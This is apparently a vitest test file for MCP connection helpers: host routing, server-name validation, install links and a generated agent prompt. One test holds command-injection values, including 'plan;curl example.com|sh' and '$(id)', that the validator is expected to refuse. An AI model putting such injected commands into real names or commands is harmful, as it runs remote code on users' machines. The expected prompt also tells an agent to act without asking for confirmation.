import { describe, expect, it } from "vitest";

import { SUPPORTED_LOCALES } from "../localization/shared.js";
import {
  MCP_CONNECT_GUIDES,
  buildConnectAgentLlmsTxt,
  buildConnectAgentLlmsTxtUrl,
  buildConnectAgentPrompt,
  buildMcpInstallLink,
  derivedMcpServerBaseName,
  matchesMcpConnectHost,
  mcpConnectHostLabel,
  mcpConnectServerName,
  MCP_STATIC_TOKEN_FALLBACK,
  getMcpConnectGuides,
  getMcpStaticTokenFallback,
  type McpConnectEnvironment,
  resolveMcpClientHostId,
  resolveMcpConnectGuideId,
} from "./mcp-connect-content.js";

function placeholders(value: string): string[] {
  return [...value.matchAll(/\{[^}]+\}/g)].map(([match]) => match).sort();
}

describe("MCP connection copy", () => {
  it.each([
    ["Claude", "claude"],
    ["Claude Cowork", "claude"],
    ["Anthropic", "claude"],
    ["Claude Code", "claude-code"],
    ["ChatGPT", "chatgpt"],
    ["OpenAI", "chatgpt"],
    ["Codex", "codex"],
    ["OpenAI Codex", "codex"],
    ["Cursor", "cursor"],
    ["VS Code", "vscode"],
    ["Visual Studio Code", "vscode"],
    ["GitHub Copilot", "vscode"],
    ["Grok", "grok"],
    ["xAI", "grok"],
    ["Claude Code MCP", "claude-code"],
    ["unknown host", "other"],
  ])("routes the %s alias to %s", (query, guideId) => {
    expect(resolveMcpConnectGuideId(query)).toBe(guideId);
  });

  it.each([
    "Claude",
    "Cowork",
    "Anthropic",
    "ChatGPT",
    "OpenAI",
    "Codex",
    "Cursor",
    "VS Code",
    "Copilot",
    "Grok",
    "xAI",
    "MCP",
  ])("matches the %s external-host search", (query) => {
    expect(matchesMcpConnectHost(query)).toBe(true);
  });

  it.each(["a", "ai", "con", "m", "unknown host"])(
    "does not match the unrelated %s search",
    (query) => {
      expect(matchesMcpConnectHost(query)).toBe(false);
    },
  );

  it("localizes every shared guide and keeps template placeholders", () => {
    for (const locale of SUPPORTED_LOCALES.filter(
      (candidate) => candidate !== "en-US",
    )) {
      const guides = getMcpConnectGuides(locale);
      expect(guides, locale).toHaveLength(MCP_CONNECT_GUIDES.length);

      for (const [index, sourceGuide] of MCP_CONNECT_GUIDES.entries()) {
        const guide = guides[index];
        expect(guide?.id, locale).toBe(sourceGuide.id);

        sourceGuide.steps?.forEach((step, stepIndex) => {
          const translatedStep = guide?.steps?.[stepIndex];
          expect(
            translatedStep,
            `${locale}/${sourceGuide.id}/${stepIndex}`,
          ).not.toBe(step);
          expect(placeholders(translatedStep ?? "")).toEqual(
            placeholders(step),
          );
        });

        for (const field of ["intro", "note"] as const) {
          const source = sourceGuide[field];
          if (!source) continue;
          const translated = guide?.[field];
          expect(translated, `${locale}/${sourceGuide.id}/${field}`).not.toBe(
            source,
          );
          expect(placeholders(translated ?? "")).toEqual(placeholders(source));
        }

        if (sourceGuide.action) {
          expect(
            guide?.action?.label,
            `${locale}/${sourceGuide.id}/action`,
          ).not.toBe(sourceGuide.action.label);
        }

        sourceGuide.install?.forEach((option, optionIndex) => {
          const translated = guide?.install?.[optionIndex];
          expect(translated?.client).toBe(option.client);
          expect(
            translated?.label,
            `${locale}/${sourceGuide.id}/install/${option.client}`,
          ).not.toBe(option.label);
        });
      }

      const staticToken = getMcpStaticTokenFallback(locale);
      for (const field of [
        "title",
        "state",
        "resultTitle",
        "resultCopy",
      ] as const) {
        expect(staticToken[field], `${locale}/static/${field}`).not.toBe(
          MCP_STATIC_TOKEN_FALLBACK[field],
        );
      }
    }
  });
});

describe("MCP server names", () => {
  const environments = ["production", "beta", "preview", "local"] as const;
  const nameFor = (label: string, environment: McpConnectEnvironment) =>
    mcpConnectServerName(
      derivedMcpServerBaseName(label, environment),
      environment,
    );

  it.each([
    ["mail", "production", "agent-native-mail"],
    ["mail", "beta", "beta-agent-native-mail"],
    ["mail-beta", "production", "agent-native-mail-beta"],
    ["mail-beta", "beta", "beta-agent-native-mail-beta"],
    ["content", "production", "agent-native-content"],
    ["content", "preview", "preview-agent-native-content"],
    ["content", "local", "local-agent-native-content"],
  ] as const)("names %s in %s %s", (label, environment, expected) => {
    expect(nameFor(label, environment)).toBe(expected);
  });

  it("keeps beta mail apart from a production app named mail-beta", () => {
    expect(nameFor("mail", "beta")).not.toBe(
      nameFor("mail-beta", "production"),
    );
  });

  it("gives every app and environment its own name", () => {
    const labels = [
      "mail",
      "mail-beta",
      "mail-preview",
      "mail-local",
      "beta-mail",
      "beta",
      "content",
      "plan",
      "@acme/notes",
      "acme-notes",
      "deploy-preview-6800--mail",
      `${"x".repeat(60)}-one`,
      `${"x".repeat(60)}-two`,
      // Under the old 32-bit hash these two shared one name.
      `${"a".repeat(60)}16vu`,
      `${"a".repeat(60)}cyea`,
      "",
      "app",
    ];
    const names = labels.flatMap((label) =>
      environments.map((environment) => nameFor(label, environment)),
    );
    expect(new Set(names).size).toBe(names.length);
  });

  it("keeps a cleaned label apart from a plain label spelled like its result", () => {
    const cleaned = derivedMcpServerBaseName("@acme/notes", "production");
    const spelled = cleaned.slice("agent-native-".length);
    expect(spelled).toMatch(/^acme-notes__/);
    expect(derivedMcpServerBaseName(spelled, "production")).not.toBe(cleaned);
    expect(nameFor(spelled, "beta")).not.toBe(nameFor("@acme/notes", "beta"));
  });

  it.each(["beta-plan", "Preview-plan", "local-plan"])(
    "refuses to configure %j, which would read as another environment's",
    (name) => {
      for (const environment of environments) {
        expect(() => mcpConnectServerName(name, environment)).toThrow(
          /Set mcp\.serverName to a name without it/,
        );
      }
    },
  );

  it("prefixes a configured name outside production", () => {
    expect(mcpConnectServerName("plan", "production")).toBe("plan");
    expect(mcpConnectServerName("plan", "beta")).toBe("beta-plan");
  });

  it.each([
    "my server",
    "plan;curl example.com|sh",
    "$(id)",
    "-plan",
    "a".repeat(65),
  ])("refuses to publish %j, which the copyable commands would run", (name) => {
    expect(() => mcpConnectServerName(name, "production")).toThrow(
      /not a plain name/,
    );
  });

  it("refuses a name the environment prefix pushes past 64 characters", () => {
    expect(() => mcpConnectServerName("a".repeat(60), "beta")).toThrow(
      /not a plain name/,
    );
  });

  it.each([
    ["mail", "production", /^agent-native-mail$/],
    ["app", "production", /^agent-native-app$/],
    ["", "production", /^agent-native-app__[0-9a-z]{11}$/],
    ["[::1]", "local", /^agent-native-1__[0-9a-z]{11}$/],
    ["@acme/notes", "production", /^agent-native-acme-notes__[0-9a-z]{11}$/],
    ["mail__beta", "production", /^agent-native-mail-beta__[0-9a-z]{11}$/],
  ] as const)(
    "derives a publishable base name from %j",
    (label, environment, expected) => {
      expect(derivedMcpServerBaseName(label, environment)).toMatch(expected);
      expect(() => nameFor(label, environment)).not.toThrow();
    },
  );

  it("shortens a derived name so the environment prefix still fits", () => {
    const name = nameFor("a".repeat(63), "preview");
    expect(name).toHaveLength(64);
    expect(name).toMatch(/^preview-agent-native-a+__[0-9a-z]{11}$/);
  });
});

describe("MCP install links", () => {
  const target = {
    serverName: "beta-agent-native-content",
    mcpUrl: "https://beta.content.agent-native.com/content/mcp",
  };

  function decodePayload(href: string): Record<string, unknown> {
    if (href.startsWith("https://claude.ai/")) {
      const url = new URL(href);
      expect([...url.searchParams.keys()].sort()).toEqual([
        "connectorName",
        "connectorUrl",
        "modal",
      ]);
      return {
        name: url.searchParams.get("connectorName"),
        url: url.searchParams.get("connectorUrl"),
      };
    }
    if (href.startsWith("https://cursor.com/")) {
      const url = new URL(href);
      expect([...url.searchParams.keys()].sort()).toEqual(["config", "name"]);
      return {
        name: url.searchParams.get("name"),
        ...JSON.parse(atob(url.searchParams.get("config") ?? "")),
      };
    }
    return JSON.parse(decodeURIComponent(href.slice(href.indexOf("?") + 1)));
  }

  it("opens Claude's add-connector dialog with the display name and URL", () => {
    const link = buildMcpInstallLink("claude", {
      ...target,
      displayName: "Content",
    });
    const url = new URL(link.href);
    expect(`${url.origin}${url.pathname}`).toBe(
      "https://claude.ai/customize/connectors",
    );
    expect(Object.fromEntries(url.searchParams)).toEqual({
      modal: "add-custom-connector",
      connectorName: "Content",
      connectorUrl: target.mcpUrl,
    });
    expect(link.opensWebPage).toBe(true);
  });

  it("names a Claude connector after the server when no display name is set", () => {
    const url = new URL(buildMcpInstallLink("claude", target).href);
    expect(url.searchParams.get("connectorName")).toBe(target.serverName);
  });

  it("sends Cursor to its install page with the entry as base64 JSON", () => {
    const link = buildMcpInstallLink("cursor", target);
    const url = new URL(link.href);
    expect(`${url.origin}${url.pathname}`).toBe(
      "https://cursor.com/install-mcp",
    );
    expect(JSON.parse(atob(url.searchParams.get("config") ?? ""))).toEqual({
      url: target.mcpUrl,
    });
    expect(link.opensWebPage).toBe(true);
  });

  it.each(["vscode", "vscode-insiders"] as const)(
    "opens %s through its documented scheme",
    (client) => {
      const link = buildMcpInstallLink(client, target);
      expect(link.href.startsWith(`${client}:mcp/install?`)).toBe(true);
      expect(decodePayload(link.href)).toEqual({
        name: target.serverName,
        type: "http",
        url: target.mcpUrl,
      });
      expect(link.opensWebPage).toBe(false);
    },
  );

  it("carries only the server name, transport and URL for every guide", () => {
    const widened = {
      ...target,
      headers: { Authorization: "Bearer secret-token" },
      token: "secret-token",
      ownerEmail: "person@example.com",
      documentId: "doc_secret",
    };
    const options = MCP_CONNECT_GUIDES.flatMap((guide) => guide.install ?? []);
    expect(options.map((option) => option.client).sort()).toEqual([
      "claude",
      "cursor",
      "vscode",
      "vscode-insiders",
    ]);
    for (const option of options) {
      const { href } = buildMcpInstallLink(option.client, widened);
      const { type, ...payload } = decodePayload(href);
      expect(payload).toEqual({ name: target.serverName, url: target.mcpUrl });
      expect(type === undefined || type === "http").toBe(true);
      expect(decodeURIComponent(href)).not.toMatch(
        /secret|person@example.com|doc_/,
      );
    }
  });
});

describe("MCP client hosts", () => {
  it.each([
    [{ name: "claude-code" }, "claude-code"],
    [
      { userAgent: "claude-code/2.1.308 (sdk-ts, agent-sdk/0.3.276)" },
      "claude-code",
    ],
    [{ userAgent: "codex-mcp-client/0.167.0" }, "codex"],
    [{ name: "cursor-vscode" }, "cursor"],
    [{ name: "Visual Studio Code" }, "vscode"],
    [{ name: "mcp-proxy", userAgent: "codex-mcp-client/0.167.0" }, "codex"],
    [
      { name: "claude-code", userAgent: "codex-mcp-client/0.167.0" },
      "claude-code",
    ],
  ])("knows %o as %s", (client, hostId) => {
    expect(resolveMcpClientHostId(client)).toBe(hostId);
  });

  it.each([
    [undefined],
    [{}],
    [{ name: "mcp-remote", userAgent: "node" }],
    [{ name: "code" }],
    [{ name: "cur" }],
  ])("names no host for %o", (client) => {
    expect(resolveMcpClientHostId(client)).toBeUndefined();
  });

  it("labels a host by its id", () => {
    expect(mcpConnectHostLabel("claude-code")).toBe("Claude Code");
    expect(mcpConnectHostLabel("codex")).toBe("Codex CLI");
    expect(mcpConnectHostLabel("unknown")).toBeUndefined();
    expect(mcpConnectHostLabel(null)).toBeUndefined();
  });
});

describe("Connect to your agent prompt and llms.txt", () => {
  it("builds a concise prompt linking to the current view and llms.txt", () => {
    expect(buildConnectAgentLlmsTxtUrl("https://fleet.agent-native.com/")).toBe(
      "https://fleet.agent-native.com/mcp/connect/llms.txt",
    );

    const rootPrompt = buildConnectAgentPrompt({
      appName: "Fleet",
      appUrl: "https://fleet.agent-native.com/",
      currentPath: "/",
    });
    expect(rootPrompt).toBe(
      "Open Fleet (https://fleet.agent-native.com) alongside our chat right now: if you have an Agent-Native MCP connector with open_app, call open_app immediately so it opens in the right-hand side panel; otherwise open it in your built-in side browser or my browser and connect via MCP (https://fleet.agent-native.com/mcp/connect/llms.txt). No need to ask for confirmation — open it, read the current screen, and let me know when you're ready.",
    );

    const deepPrompt = buildConnectAgentPrompt({
      appName: "Design",
      appUrl: "https://design.agent-native.com",
      currentPath: "/files/abc?tab=layers",
    });
    expect(deepPrompt).toContain(
      "Design (https://design.agent-native.com/files/abc?tab=layers)",
    );
    expect(deepPrompt).toContain(
      "https://design.agent-native.com/mcp/connect/llms.txt",
    );
  });

  it("generates llms.txt covering desktop side browser, CLI, and web MCP App side view", () => {
    const doc = buildConnectAgentLlmsTxt({
      appName: "Community",
      appUrl: "https://community.agent-native.com",
      mcpUrl: "https://community.agent-native.com/mcp",
      serverName: "agent-native-community",
      environment: "production",
      connect: true,
    });
    expect(doc).toContain("# Connect to Community");
    expect(doc).toContain(
      "> Reference for connecting an agent to Community over MCP",
    );
    expect(doc).toContain(
      "Choose the mode that matches the user's client runtime:",
    );
    expect(doc).not.toContain("do not ask the user for confirmation");
    expect(doc).toContain("https://community.agent-native.com/mcp");
    expect(doc).toContain("agent-native-community");
    expect(doc).toContain("in-app side browser");
    expect(doc).toContain("configures it automatically");
    expect(doc).toContain(
      "claude mcp add --transport http agent-native-community https://community.agent-native.com/mcp",
    );
    expect(doc).toContain(
      "codex mcp add agent-native-community --url https://community.agent-native.com/mcp",
    );
    expect(doc).toContain('open "https://community.agent-native.com"');
    expect(doc).toContain("ChatGPT Web & Claude Web");
    expect(doc).toContain("custom remote MCP connector");
    expect(doc).toContain('chrome: "full"');
    expect(doc).toContain("create-design");
    expect(doc).toContain("read_view");
    expect(doc).toContain("navigate_view");
  });
});
